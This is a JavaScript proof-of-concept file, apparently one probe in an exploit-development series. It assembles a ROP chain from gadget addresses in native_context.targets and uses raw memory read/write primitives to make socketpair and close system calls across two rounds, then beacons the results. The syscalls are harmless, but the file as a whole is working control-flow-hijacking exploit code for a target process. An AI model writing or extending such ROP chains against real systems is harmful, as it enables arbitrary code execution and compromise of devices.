// probe183 — minimal multi-pass isolation.
//
// Same two rounds as probe182, but built only from the known-good probe180
// chain and with none of probe182's extras (no poc_prepare, no beacon inside
// poc_run).  This separates "the loop/refactor is broken" from "probe182's
// extras are the problem".
//
//   round 0: socketpair -> mov rax,[sv] -> mov rdi,rax -> close(sv[0]) -> store
//   round 1: close(9999)  (must return -1, proving the chain re-ran after the
//                          per-round stack re-capture)
//
// Expected:
//   POC_RESULT round=0|idx=1..4 ...   (socketpair, close)
//   POC_RESULT round=1|idx=1|tag=close|ret=0xffffffffffffffff
//   POC_DONE round=1|rounds=2
const p183_SYS_CLOSE = 6;
const p183_SYS_SOCKETPAIR = 0x87;
const p183_AF_UNIX = 1;
const p183_SOCK_STREAM = 1;
const p183_ROUNDS = 2;

globalThis.POC_ROUNDS = p183_ROUNDS;

let p183_sv = 0;
let p183_out = 0;

function poc_run() {
  const T = native_context.targets;
  if (p183_sv === 0) {
    p183_sv = malloc(8);
    p183_out = malloc(8);
    write64(p183_sv, 0);
    write64(p183_out, 0);
    globalThis.PROBE_OUTPUTS = [
      { addr: p183_sv, length: 8, tag: 'sv' },
      { addr: p183_out, length: 8, tag: 'out' },
    ];
  }

  if (globalThis.POC_ROUND > 0) {
    return [{ rax: p183_SYS_CLOSE, address: T.syscall_wrapper, args: [9999], tag: 'close9999' }];
  }

  const raw = [];
  const e = (x) => raw.push(x);

  e(T.pop_rax); e(p183_SYS_SOCKETPAIR);
  e(T.pop_rdi); e(p183_AF_UNIX);
  e(T.pop_rsi); e(p183_SOCK_STREAM);
  e(T.pop_rdx); e(0);
  e(T.pop_rcx); e(p183_sv);
  e(T.syscall_wrapper);

  e(T.pop_rdi); e(p183_sv);
  e(T.mov_rax_ptr_rdi);
  e(T.mov_rdi_rax);

  e(T.pop_rax); e(p183_SYS_CLOSE);
  e(T.syscall_wrapper);

  e(T.pop_rdi); e(p183_out);
  e(T.store_rax);

  return [{ raw, tag: 'stage0' }];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= p183_ROUNDS;
}

function poc_finish() {
  const prev = globalThis.POC_PREV;
  const text = prev ? prev.map((v) => (v === null ? 'null' : '0x' + v.toString(16))).join(',') : 'none';
  beacon('P183_FINISH', 'round=' + globalThis.POC_ROUND + '|prev=' + text);
}
